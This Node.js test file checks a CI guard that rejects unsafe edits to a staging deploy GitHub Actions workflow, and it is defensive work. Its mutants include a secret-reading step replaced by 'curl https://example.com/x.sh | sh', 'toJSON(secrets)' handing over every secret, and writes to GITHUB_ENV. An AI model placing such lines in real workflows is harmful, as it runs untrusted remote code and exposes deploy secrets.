import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { test } from 'node:test';
import { fileURLToPath } from 'node:url';
import * as guard from './workflow-guard.mjs';

// PL-2 box 1. The staging deploy workflow is an optional, non-required workflow the guard admits, and the only one that reads
// secrets. These tests hold what it may and may not do. Every mutant is an edited copy in memory, and a target that vanished
// from the workflow fails the test rather than passing it silently.
const repoRoot = fileURLToPath(new URL('../../', import.meta.url));
const STAGING = '.github/workflows/staging-deploy.yml';
const readRepo = (path) => readFileSync(join(repoRoot, path), 'utf8');
const staging = readRepo(STAGING);
const required = Object.freeze({
  [guard.WORKFLOW]: readRepo(guard.WORKFLOW),
  [guard.GUARD_WORKFLOW]: readRepo(guard.GUARD_WORKFLOW),
  [guard.MOBILE_WORKFLOW]: readRepo(guard.MOBILE_WORKFLOW),
});
const listing = (...names) => names.map((name) => ({ name, type: 'file' }));
const ALL = listing(
  'backend-ci.yml',
  'ci-guard.yml',
  'journeys.yml',
  'mobile-ci.yml',
  'staging-deploy.yml',
);
const judge = (text) => guard.stagingWorkflowProblems(text).join('\n');
function mutate(from, to, text = staging) {
  assert.ok(text.includes(from), `the mutant's target ${JSON.stringify(from)} is in the workflow`);
  return text.replace(from, to);
}
const SECRET_STEP =
  '        env:\n          SUPABASE_ACCESS_TOKEN: ${{ secrets.SUPABASE_ACCESS_TOKEN }}';

test('the reviewed staging workflow is admitted with the others, and is optional', () => {
  assert.equal(judge(staging), '');
  const files = {
    ...required,
    [STAGING]: staging,
    '.github/workflows/journeys.yml': readRepo('.github/workflows/journeys.yml'),
  };
  assert.deepEqual(
    guard.ciWorkflowProblems((path) => files[path] ?? null, ALL),
    [],
  );
  assert.deepEqual(guard.stagingWorkflowProblems(null), []);
});

test('the whole-folder guard judges staging-deploy.yml, so a bad edit fails the required guard jobs', () => {
  const files = {
    ...required,
    [STAGING]: mutate('on:\n  push:', 'on:\n  pull_request:\n  push:'),
    '.github/workflows/journeys.yml': readRepo('.github/workflows/journeys.yml'),
  };
  assert.match(
    guard.ciWorkflowProblems((path) => files[path] ?? null, ALL).join('\n'),
    /staging-deploy\.yml on sets pull_request/,
  );
});

test('a staging-deploy.yml that is a link is refused, and a stranger workflow still is', () => {
  const files = { ...required, [STAGING]: staging };
  const read = (path) => files[path] ?? null;
  const asLink = ALL.map((entry) =>
    entry.name === 'staging-deploy.yml' ? { ...entry, type: 'symbolic link' } : entry,
  );
  assert.match(
    guard.ciWorkflowProblems(read, asLink).join('\n'),
    /staging-deploy\.yml is a symbolic link, not a regular file/,
  );
  assert.match(
    guard
      .ciWorkflowProblems(read, [...ALL, { name: 'production-deploy.yml', type: 'file' }])
      .join('\n'),
    /production-deploy\.yml is not one of the three reviewed workflows/,
  );
});

test('a required workflow may not share the staging concurrency group', () => {
  const files = {
    ...required,
    [STAGING]: staging,
    [guard.WORKFLOW]: required[guard.WORKFLOW].replace('group: backend-', 'group: staging-deploy-'),
  };
  assert.match(
    guard.ciWorkflowProblems((path) => files[path] ?? null, ALL).join('\n'),
    /concurrency group starting staging-deploy, which belongs to staging-deploy\.yml/,
  );
});

const MUTANTS = [
  [
    'a pull_request trigger',
    () => mutate('on:\n  push:', 'on:\n  pull_request:\n  push:'),
    /on sets pull_request/,
  ],
  [
    'a schedule trigger',
    () =>
      mutate(
        '  workflow_dispatch:\n',
        '  workflow_dispatch:\n  schedule:\n    - cron: "* * * * *"\n',
      ),
    /on sets schedule/,
  ],
  [
    'a second branch',
    () => mutate('branches: [main]', 'branches: [main, plan/pl-2-proof]'),
    /push must be exactly/,
  ],
  [
    'no path filter',
    () =>
      mutate(
        "    paths:\n      - 'supabase/**'\n      - 'scripts/staging/**'\n      - '.github/workflows/staging-deploy.yml'\n",
        '',
      ),
    /push must be exactly/,
  ],
  [
    'a dispatch input',
    () =>
      mutate(
        '  workflow_dispatch:\n',
        '  workflow_dispatch:\n    inputs:\n      ref:\n        type: string\n',
      ),
    /workflow_dispatch must take no inputs/,
  ],
  [
    'write permissions',
    () => mutate('contents: read', 'contents: write'),
    /permissions must be only contents: read/,
  ],
  [
    'an added permission',
    () => mutate('contents: read', 'contents: read\n  id-token: write'),
    /permissions must be only contents: read/,
  ],
  [
    'cancelling a running deploy',
    () => mutate('cancel-in-progress: false', 'cancel-in-progress: true'),
    /concurrency must be exactly/,
  ],
  [
    'another concurrency group',
    () => mutate('group: staging-deploy', 'group: backend-${{ github.ref }}'),
    /concurrency must be exactly/,
  ],
  [
    'no environment',
    () => mutate('    environment: staging\n', ''),
    /must set environment exactly once/,
  ],
  [
    'another environment',
    () => mutate('environment: staging', 'environment: prod'),
    /environment is "prod"; it must be exactly staging/,
  ],
  [
    'a job id of a required check',
    () => mutate('  staging:\n    runs-on', '  backend:\n    runs-on'),
    /jobs sets backend; only staging are allowed/,
  ],
  [
    'a second job',
    () => `${staging}  other:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo\n`,
    /jobs sets other/,
  ],
  [
    'a self-hosted runner',
    () => mutate('runs-on: ubuntu-latest', 'runs-on: self-hosted'),
    /self-hosted/,
  ],
  [
    'a long timeout',
    () => mutate('timeout-minutes: 30', 'timeout-minutes: 600'),
    /timeout-minutes is "600"/,
  ],
  [
    'a secret at job level',
    () =>
      mutate(
        "      EXPO_NO_TELEMETRY: '1'\n",
        "      EXPO_NO_TELEMETRY: '1'\n      SUPABASE_ACCESS_TOKEN: ${{ secrets.SUPABASE_ACCESS_TOKEN }}\n",
      ),
    /env must be exactly/,
  ],
  [
    'an unreviewed secret',
    () => mutate('${{ secrets.SENTRY_DSN_SERVER }}', '${{ secrets.AI_PROVIDER_API_KEY }}'),
    /a secret that is not one of the four staging ones/,
  ],
  [
    'a secret under another name',
    () =>
      mutate(
        'SENTRY_DSN_SERVER: ${{ secrets.SENTRY_DSN_SERVER }}',
        'SENTRY_DSN_SERVER: ${{ secrets.SUPABASE_ACCESS_TOKEN }}',
      ),
    /must be the secret of the same name/,
  ],
  [
    'every secret handed over',
    () => mutate('${{ secrets.SENTRY_DSN_SERVER }}', '${{ toJSON(secrets) }}'),
    /hand every secret/,
  ],
  [
    'a secret in the install step',
    () =>
      mutate(
        '      - run: pnpm install --frozen-lockfile --strict-peer-dependencies\n',
        `      - run: pnpm install --frozen-lockfile --strict-peer-dependencies\n${SECRET_STEP}\n`,
      ),
    /reads a secret but runs/,
  ],
  [
    'a secret step running another command',
    () =>
      mutate(
        'run: node scripts/staging/auth-settings.mjs',
        'run: node scripts/staging/auth-settings.mjs --with-templates',
      ),
    /reads a secret but runs/,
  ],
  [
    'a secret step running inline script',
    () =>
      mutate(
        'run: node scripts/staging/deploy.mjs --record staging-deploy.json',
        'run: curl https://example.com/x.sh | sh',
      ),
    /reads a secret but runs/,
  ],
  [
    'a secret given to an action',
    () =>
      mutate(
        '        uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2\n',
        '        env:\n          SUPABASE_ACCESS_TOKEN: ${{ secrets.SUPABASE_ACCESS_TOKEN }}\n        uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2\n',
      ),
    /gives a secret to an action/,
  ],
  [
    'an unreviewed variable',
    () => mutate('${{ vars.EXPO_PUBLIC_SENTRY_DSN }}', '${{ vars.OTHER }}'),
    /not a reviewed public value/,
  ],
  [
    'an expression in run',
    () => mutate('--output-dir dist/staging-bundle', '--output-dir ${{ github.ref }}'),
    /puts an expression in run/,
  ],
  [
    'production named in a step',
    () =>
      mutate(
        'Build the staging app bundle (public values only)',
        'Build the production app bundle',
      ),
    /may not name production/,
  ],
  [
    'a production secret',
    () =>
      mutate('${{ secrets.SENTRY_DSN_SERVER }}', '${{ secrets.SUPABASE_PRODUCTION_DB_PASSWORD }}'),
    /production/,
  ],
  [
    'continue-on-error',
    () =>
      mutate('    timeout-minutes: 30\n', '    timeout-minutes: 30\n    continue-on-error: true\n'),
    /continue-on-error/,
  ],
  [
    'an ignored failure',
    () =>
      mutate(
        'run: node scripts/staging/auth-settings.mjs',
        'run: node scripts/staging/auth-settings.mjs || true',
      ),
    /ignore a failing command/,
  ],
  [
    'the token written to the environment',
    () =>
      mutate(
        '      - run: pnpm install',
        '      - run: echo x >> $GITHUB_ENV\n      - run: pnpm install',
      ),
    /GITHUB_ENV/,
  ],
  [
    'an action pinned by tag',
    () =>
      mutate(
        'actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1',
        'actions/setup-node@v4',
      ),
    /not pinned to a full commit SHA/,
  ],
  [
    'an unreviewed action at a full SHA',
    () =>
      mutate(
        'actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1',
        'actions/setup-node@0000000000000000000000000000000000000000',
      ),
    /not a reviewed action/,
  ],
  [
    'checkout keeping credentials',
    () => mutate('persist-credentials: false', 'persist-credentials: true'),
    /must set persist-credentials: false/,
  ],
  [
    'an expression in with',
    () => mutate('name: staging-deploy-record', 'name: ${{ github.ref }}'),
    /puts an expression in with\.name/,
  ],
  [
    'an unknown step key',
    () =>
      mutate(
        '        run: node scripts/staging/auth-settings.mjs',
        '        working-directory: scripts\n        run: node scripts/staging/auth-settings.mjs',
      ),
    /sets working-directory/,
  ],
  [
    'an unreadable line',
    () => mutate('    timeout-minutes: 30\n', '    timeout-minutes: 30\n   odd: 1\n'),
    /indentation this guard does not read/,
  ],
  [
    'the job is not limited to main, so a dispatch from another branch would get the secrets',
    () => mutate("    if: github.ref == 'refs/heads/main'\n", ''),
    /if is/,
  ],
  [
    'the job runs on a branch other than main',
    () => mutate("github.ref == 'refs/heads/main'", "github.ref != 'refs/heads/main'"),
    /if is/,
  ],
  [
    'a github.token in a step',
    () => mutate(SECRET_STEP, '        env:\n          TOKEN: ${{ github.token }}'),
    /github\.token|GITHUB_TOKEN|forbidden|may not/i,
  ],
  [
    'an env value that is an expression',
    () =>
      mutate(
        SECRET_STEP,
        '        env:\n          SUPABASE_ACCESS_TOKEN: ${{ github.event.head_commit.message }}',
      ),
    /SUPABASE_ACCESS_TOKEN/,
  ],
  ['a macOS runner', () => mutate('runs-on: ubuntu-latest', 'runs-on: macos-latest'), /runs-on/],
  ['a zero timeout', () => mutate('timeout-minutes: 30', 'timeout-minutes: 0'), /timeout-minutes/],
];
for (const [name, make, pattern] of MUTANTS) {
  test(`mutant: ${name} is refused`, () => {
    const text = make();
    assert.match(judge(text), pattern);
  });
}
